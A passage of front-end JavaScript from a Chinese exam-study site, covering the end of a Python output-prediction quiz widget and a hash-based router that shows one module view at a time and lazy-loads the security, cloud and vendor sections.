      var next = S.cur + 1;
      if (next < TASKS.length) {
        var btn = document.createElement("button");
        btn.className = "py-next";
        btn.textContent = "下一关 →";
        btn.type = "button";
        btn.addEventListener("click", function () { S.cur = next; renderList(); renderTask(); });
        out.appendChild(btn);
      } else {
        var p = document.createElement("p");
        p.className = "py-ok";
        p.innerHTML = "<b>8 关全过了。</b>语义细节这一层可以收；编程题还得自己动手写完整。";
        out.appendChild(p);
      }
    } else {
      out.innerHTML = '<p class="py-no"><b>不对。</b>再看一遍代码：' + esc(t.hint) + "</p>";
    }
  }

  function mount() {
    var host = document.getElementById("labPy");
    if (!host || host._mounted) return;
    host._mounted = true;
    load();
    host.innerHTML = '<div class="labwrap">' +
      '<aside class="labtasks"><div class="lt-h"><span>关卡</span><b id="pyProg">0 / 8</b></div>' +
      '<div id="pyList"></div>' +
      '<div class="lt-h" style="border-top:1px solid var(--line);border-bottom:0;color:var(--mute);font-size:11.5px">' +
      "<span>点关卡看代码</span><span>判输出</span></div></aside>" +
      "<div><div class=\"labbay\"><div class=\"lb-h\"><span class=\"dots\"><i></i><i></i><i></i></span>" +
      '<span class="lb-t">python 3 · 读代码判输出</span><span class="lb-r">' +
      '<button id="pyReset">重来</button></span></div>' +
      '<pre class="pycode" id="pyCode"></pre></div>' +
      '<div class="labbrief" id="pyBrief"></div></div></div>';

    document.getElementById("pyList").addEventListener("click", function (e) {
      var it = e.target.closest ? e.target.closest(".lt-item") : null;
      if (!it) return;
      S.cur = parseInt(it.getAttribute("data-i"), 10) || 0;
      renderList(); renderTask();
    });
    document.getElementById("pyReset").addEventListener("click", function () {
      S.done = {}; save(); renderList(); renderTask();
    });
    renderList(); renderTask();
  }

  window.__LD_PY = { mount: mount, tasks: TASKS, done: function () { load(); return doneCount(); } };
})();

/* 一屏一个模块的路由（2026-12-14）
   原来 12 个模块首尾相接堆成一长卷，改一个模块要在几千行里找位置，浏览时也得一路滚。
   现在每个模块是独立 view：地址栏 #模块名 决定显示哪一个，默认回平台概览。
   深链保持兼容：#wps2 / #wps1 归到 wps，任何子锚点按它所在的 section 归属。 */
(function () {
  "use strict";

  var VIEWS = ["plat", "final", "syllabus", "bank", "security", "cloud", "vendors", "lab", "resources",
               "notes", "wps", "method", "volumes", "import", "legal"];
  var BELONG = { top: "plat", home: "plat", wps1: "wps", wps2: "wps", res: "resources", note: "notes",
                 sec: "security", outline: "security", cd: "cloud", clouddrop: "cloud", vd: "vendors" };
  var last = "";

  function resolve(h) {
    h = (h || "").replace(/^#/, "");
    if (!h) return "plat";
    var v = BELONG[h] || h;
    if (VIEWS.indexOf(v) >= 0) return v;
    var el = document.getElementById(h);
    if (el && el.closest) {
      var s = el.closest("section.sec");
      if (s && s.id) return s.id;
    }
    return "plat";
  }

  function apply(v) {
    if (last === v) return;
    last = v;
    document.body.setAttribute("data-view", v);
    var secs = document.querySelectorAll("section.sec"), i;
    for (i = 0; i < secs.length; i++) secs[i].classList.toggle("act", secs[i].id === v);
    var links = document.querySelectorAll(".nav a,.mnav a");
    for (i = 0; i < links.length; i++) {
      var t = (links[i].getAttribute("href") || "").replace("#", "");
      links[i].classList.toggle("on", t === v);
    }
    /* 全屏练习层（做题 / 模考 / 知识卷阅读）都是 fixed 覆盖的，换模块时先收起来，
       免得它压在新模块上面 */
    var sts = document.querySelectorAll(".stage");
    for (i = 0; i < sts.length; i++) if (!sts[i].hidden) sts[i].hidden = true;
    if (document.body.style.overflow === "hidden") document.body.style.overflow = "";
    /* 记录页的数据是本机实时算的：每次进这个模块重算一遍，别显示上次的旧数 */
    if (v === "notes" && window.__LD_REC) {
      try { window.__LD_REC(); } catch (e) {}
    }
    /* 网安大纲 116KB，进这个视图才拉；和记录页同一个做法 */
    if (v === "security" && window.__LD_OPEN_SEC) {
      try { window.__LD_OPEN_SEC(); } catch (e) {}
    }
    /* 云盘清单同理，进视图才读 */
    if (v === "cloud" && window.__LD_OPEN_CLOUD) {
      try { window.__LD_OPEN_CLOUD(); } catch (e) {}
    }
    /* 三家机构的原文存档，同理 */
    if (v === "vendors" && window.__LD_OPEN_VENDORS) {
      try { window.__LD_OPEN_VENDORS(); } catch (e) {}
    }
  }

  function route() {
    var h = (location.hash || "").replace(/^#/, "");
    apply(resolve(h));
    var el = h && h !== "top" ? document.getElementById(h) : null;
    if (el && el.tagName) {
      try { el.scrollIntoView({ block: "start" }); } catch (e) { el.scrollIntoView(); }
    } else {
      window.scrollTo(0, 0);
    }
  }

  window.addEventListener("hashchange", route);
  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", route);
  } else {
    route();
  }
  window.__LD_ROUTE = route;
  window.__LD_APPLY = apply;
  window.__LD_SHOW = function (v) { location.hash = v; };
})();
